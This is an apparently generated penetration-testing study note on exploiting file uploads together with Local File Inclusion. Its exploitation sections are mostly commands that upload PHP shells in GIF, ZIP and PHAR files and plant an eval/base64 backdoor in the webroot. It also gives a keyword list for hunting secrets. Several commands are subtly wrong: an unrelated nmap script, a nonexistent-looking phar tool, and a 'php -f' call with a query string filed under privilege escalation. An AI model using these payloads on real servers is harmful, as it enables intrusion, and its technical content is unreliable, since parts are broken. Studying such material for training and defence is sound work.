```markdown
---
tags:
  - cpts
  - penetration-testing
  - file-upload-lfi
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# File Upload + LFI

> **🎯 Objective:** Understand and exploit file upload vulnerabilities combined with Local File Inclusion (LFI) to execute arbitrary code.

---

## 📋 Overview

File upload vulnerabilities allow attackers to upload malicious files to a web server. When combined with LFI, these uploaded files can be executed as PHP scripts or used to include sensitive system files.

**Key Concepts:**
- File Upload Vulnerabilities
- Local File Inclusion (LFI)
- Malicious Image Files
- Zip and Phar Archives

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-gitlab-backup-detect <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -X POST -F "file=@shell.php" http://<TARGET_IP>/upload/
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `shell.php` | Malicious PHP script for remote code execution |
| `phar://file.jpg/shell.txt` | Phar archive containing a malicious file |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| File upload without validation | Remote Code Execution (RCE) possible | High |
| LFI vulnerability in web application | Access to sensitive files and system commands | Critical |

### Misconfiguration Checklist
- [ ] Unrestricted file uploads
- [ ] Lack of input validation for uploaded files
- [ ] Insecure file inclusion practices

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Malicious Image File (GIF)
```bash
curl -X POST -F "file=@malicious.gif" http://<TARGET_IP>/upload/
```

### Attack Vector 2: Zip Archive with PHP Shell
```bash
zip -r malicious.zip shell.php file.jpg
curl -X POST -F "file=@malicious.zip" http://<TARGET_IP>/upload/
```

### Attack Vector 3: Phar Archive with Malicious File
```bash
phar-create.sh --name=malicious.phar --file=file.jpg/shell.txt
curl -X POST -F "file=@malicious.phar" http://<TARGET_IP>/upload/
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
php -f /path/to/uploaded/shell.php?cmd=id
```

### Persistence & Lateral Movement
```bash
echo 'eval(base64_decode($_GET["cmd"]));' > /var/www/html/backdoor.php
curl http://<TARGET_IP>/backdoor.php?cmd=whoami
```

---

## 🗺️ Exam Mental Model

```text
File Upload + LFI -> Malicious Files (GIF, ZIP, PHAR) -> Remote Code Execution
```

> [!SUCCESS] File Upload Rule of Thumb
> Always check for file type validation and input sanitization in web applications.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Unrestricted file uploads | Monitor logs for unusual file types or sizes | Implement strict file upload restrictions |
| LFI vulnerabilities | Use WAF rules to block suspicious requests | Sanitize and validate user input |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. File upload vulnerabilities can be exploited to execute arbitrary code.
> 2. LFI can be used to include malicious files uploaded via file upload vulnerabilities.
> 3. Use strict validation and sanitization for both file uploads and input handling.

---

## 🔗 Related Topics

- [[File Upload Vulnerabilities]]
- [[Local File Inclusion (LFI)]]
- [[PHP Security]]

---

## 🧪 Practice

- [ ] HTB Room: FileUpload
- [ ] CTF Challenge: Malicious Images
- [ ] Reproduce exploit manually without tools
```